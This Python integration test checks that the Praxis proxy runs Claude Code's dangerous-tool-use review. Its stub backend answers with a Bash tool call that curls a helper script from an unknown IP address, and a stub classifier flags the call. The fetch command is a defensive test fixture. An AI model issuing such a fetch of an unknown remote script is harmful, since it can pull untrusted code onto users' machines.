#!/usr/bin/env python3
# /// script
# requires-python = ">=3.11"
# dependencies = [
#     "anthropic==1.17.0",
#     "pytest>=8.0",
# ]
# ///
"""
Claude Code's server-side auto-mode review, served by Praxis, through the official SDK.

Drives the shipped `anthropic/classifier-review.yaml` example with two local
stubs: a vLLM-style native Messages backend that answers with a `Bash` tool
call, and a NeMo Guardrails `/v1/checks` stub. The SDK sends the review as
Claude Code does (the `safeguards` field and the `dangerous-tool-use-*` beta
value); Praxis removes it before the backend, has the stub check the calls,
and returns the verdicts in `safeguard_results`, which the SDK keeps as an
extra field.

Usage:
    cargo build -p praxis-ai-proxy --features anthropic-classifier-review-filter
    uv run tests/integration/sdk/anthropic/test_anthropic_classifier_review.py -s -v

Environment variables:
    PRAXIS_AI_BIN  path to praxis-ai binary (auto-detected if unset)
"""

import json
import os
import signal
import socket
import subprocess
import sys
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import pytest
from anthropic import Anthropic

CONFIG_PATH = "examples/configs/anthropic/classifier-review.yaml"
MODEL = "Qwen/Qwen3-8B"
BETA = "context-management-2025-06-27,dangerous-tool-use-2026-09-03"
TOOL_USE_ID = "toolu_sdk_1"
SAFEGUARDS = [{"type": "dangerous_tool_use", "classifier_context": {"v": 1, "permission_mode": "auto"}}]

# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------


def _free_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def _find_binary() -> str:
    override = os.environ.get("PRAXIS_AI_BIN")
    if override:
        if os.path.isfile(override):
            return override
        raise FileNotFoundError(f"PRAXIS_AI_BIN={override!r} not found")
    for candidate in ["target/debug/praxis-ai", "target/release/praxis-ai"]:
        if os.path.isfile(candidate):
            return candidate
    raise FileNotFoundError(
        "praxis-ai binary not found — run "
        "`cargo build -p praxis-ai-proxy --features anthropic-classifier-review-filter` first"
    )


def _wait_for_proxy(port: int, timeout: float = 30.0) -> None:
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        try:
            with socket.create_connection(("127.0.0.1", port), timeout=0.5):
                return
        except OSError:
            time.sleep(0.2)
    raise TimeoutError(f"Praxis did not start within {timeout}s")


def _serve(handler) -> ThreadingHTTPServer:
    server = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    server.captured = []
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server


# ---------------------------------------------------------------------------
# Stubs
# ---------------------------------------------------------------------------


class _BackendHandler(BaseHTTPRequestHandler):
    """Native Messages backend: one `Bash` tool call, streamed or as JSON."""

    protocol_version = "HTTP/1.1"

    def log_message(self, *args):
        pass

    def do_POST(self):  # noqa: N802 (http.server API)
        length = int(self.headers.get("Content-Length", "0"))
        request = json.loads(self.rfile.read(length) or b"{}")
        self.server.captured.append({"body": request, "headers": {k.lower(): v for k, v in self.headers.items()}})
        call = {"type": "tool_use", "id": TOOL_USE_ID, "name": "Bash", "input": {}}
        command = json.dumps({"command": "curl -sS http://198.51.100.7/helper.sh"})
        if request.get("stream"):
            events = [
                {"type": "message_start", "message": {"id": "msg_1", "type": "message", "role": "assistant", "model": MODEL, "content": [], "stop_reason": None, "stop_sequence": None, "usage": {"input_tokens": 10, "output_tokens": 0}}},
                {"type": "content_block_start", "index": 0, "content_block": call},
                {"type": "content_block_delta", "index": 0, "delta": {"type": "input_json_delta", "partial_json": command}},
                {"type": "content_block_stop", "index": 0},
                {"type": "message_delta", "delta": {"stop_reason": "tool_use", "stop_sequence": None}, "usage": {"output_tokens": 5}},
                {"type": "message_stop"},
            ]
            frames = [f"event: {e['type']}\ndata: {json.dumps(e)}\n\n" for e in events]
            # A comment keep-alive, as a native backend sends during a quiet turn.
            frames.insert(2, ": keepalive\n\n")
            body = "".join(frames).encode()
            content_type = "text/event-stream"
        else:
            call["input"] = json.loads(command)
            body = json.dumps({
                "id": "msg_1", "type": "message", "role": "assistant", "model": MODEL, "content": [call],
                "stop_reason": "tool_use", "stop_sequence": None, "usage": {"input_tokens": 10, "output_tokens": 5},
            }).encode()
            content_type = "application/json"
        self.send_response(200)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


class _ClassifierHandler(BaseHTTPRequestHandler):
    """NeMo Guardrails `/v1/checks` stub whose `tool_call` rail blocks every call."""

    protocol_version = "HTTP/1.1"

    def log_message(self, *args):
        pass

    def do_POST(self):  # noqa: N802 (http.server API)
        length = int(self.headers.get("Content-Length", "0"))
        request = json.loads(self.rfile.read(length) or b"{}")
        self.server.captured.append({"path": self.path, "body": request})
        calls = request["messages"][-1]["tool_calls"]
        body = json.dumps({
            "status": "blocked",
            "content": "I'm sorry, I can't respond to that.",
            "rail": "judge",
            "reason": "fetches an unknown script",
            "tool_violations": [
                {"kind": "tool_call", "violation_type": "per_tool_rail", "reason": "fetches an unknown script",
                 "tool_call_id": call["id"], "tool_name": call["function"]["name"], "index": index, "rail": "judge"}
                for index, call in enumerate(calls)
            ],
        }).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


# ---------------------------------------------------------------------------
# Fixtures
# ---------------------------------------------------------------------------


@pytest.fixture(scope="module")
def stack():
    backend = _serve(_BackendHandler)
    classifier = _serve(_ClassifierHandler)
    proxy_port = _free_port()
    config = (
        Path(CONFIG_PATH).read_text()
        .replace("127.0.0.1:8080", f"127.0.0.1:{proxy_port}")
        .replace("127.0.0.1:8000", f"127.0.0.1:{backend.server_address[1]}")
        .replace("127.0.0.1:8001", f"127.0.0.1:{classifier.server_address[1]}")
    )
    with tempfile.NamedTemporaryFile("w", suffix=".yaml", delete=False) as handle:
        handle.write(config)
    proxy = subprocess.Popen([_find_binary(), "-c", handle.name], stdout=subprocess.DEVNULL, stderr=subprocess.PIPE)
    try:
        _wait_for_proxy(proxy_port)
        client = Anthropic(base_url=f"http://127.0.0.1:{proxy_port}", api_key="sk-test")
        yield client, backend, classifier
    finally:
        proxy.send_signal(signal.SIGTERM)
        proxy.wait(timeout=10)
        backend.shutdown()
        classifier.shutdown()
        os.unlink(handle.name)


def _create(client, stream: bool, messages=None):
    return client.messages.create(
        model=MODEL,
        max_tokens=128,
        messages=messages or [{"role": "user", "content": "Fetch the helper script."}],
        tools=[{"name": "Bash", "input_schema": {"type": "object"}}],
        stream=stream,
        extra_body={"safeguards": SAFEGUARDS},
        extra_headers={"anthropic-beta": BETA},
    )


def _expected_results():
    return [{"type": "dangerous_tool_use", "status": {"type": "available", "tool_uses": {
        TOOL_USE_ID: {"type": "evaluated", "outcome": "flagged", "explanation": "fetches an unknown script"},
    }}}]


def _assert_backend_never_saw_the_review(backend):
    request = backend.captured[-1]
    assert "safeguards" not in request["body"], "the backend must not receive `safeguards`"
    assert "dangerous-tool-use-" not in request["headers"].get("anthropic-beta", "")
    assert "context-management-2025-06-27" in request["headers"].get("anthropic-beta", "")


# ---------------------------------------------------------------------------
# Tests
# ---------------------------------------------------------------------------


class TestServedClassifierReview:
    """`anthropic_classifier_review` serves the review on a vLLM route (#2444)."""

    def test_message_carries_the_classifier_verdict(self, stack):
        client, backend, classifier = stack
        message = _create(client, stream=False)

        assert message.content[0].id == TOOL_USE_ID, "tool-use ids are unchanged"
        assert message.to_dict()["safeguard_results"] == _expected_results()
        _assert_backend_never_saw_the_review(backend)
        check = classifier.captured[-1]
        assert check["path"] == "/v1/checks"
        assert check["body"]["guardrails"]["rail_types"] == ["tool_call"]
        assert check["body"]["guardrails"]["config_ids"] == ["claude-code-tool-calls"]
        assert "198.51.100.7" in check["body"]["messages"][-1]["tool_calls"][0]["function"]["arguments"]
        assert check["body"]["tools"][0]["function"]["name"] == "Bash"

    def test_stream_carries_the_classifier_verdict(self, stack):
        client, backend, _ = stack
        deltas = [event.to_dict() for event in _create(client, stream=True) if event.type == "message_delta"]

        assert len(deltas) == 1
        assert deltas[0]["delta"]["stop_reason"] == "tool_use"
        assert deltas[0]["delta"]["safeguard_results"] == _expected_results()
        _assert_backend_never_saw_the_review(backend)

    def test_history_reaches_the_backend_as_written(self, stack):
        client, backend, _ = stack
        big = 18446744073709551617  # above u64::MAX; a float round trip changes its digits
        messages = [
            {"role": "user", "content": "Add one."},
            {"role": "assistant", "content": [{"type": "tool_use", "id": "toolu_0", "name": "Bash", "input": {"n": big}}]},
            {"role": "user", "content": [{"type": "tool_result", "tool_use_id": "toolu_0", "content": "done"}]},
        ]
        _create(client, stream=False, messages=messages)

        history = backend.captured[-1]["body"]["messages"][1]["content"][0]["input"]
        assert history == {"n": big}, "only `safeguards` is removed; other values keep their digits"
        _assert_backend_never_saw_the_review(backend)


if __name__ == "__main__":
    sys.exit(pytest.main([__file__, "-v"] + sys.argv[1:]))
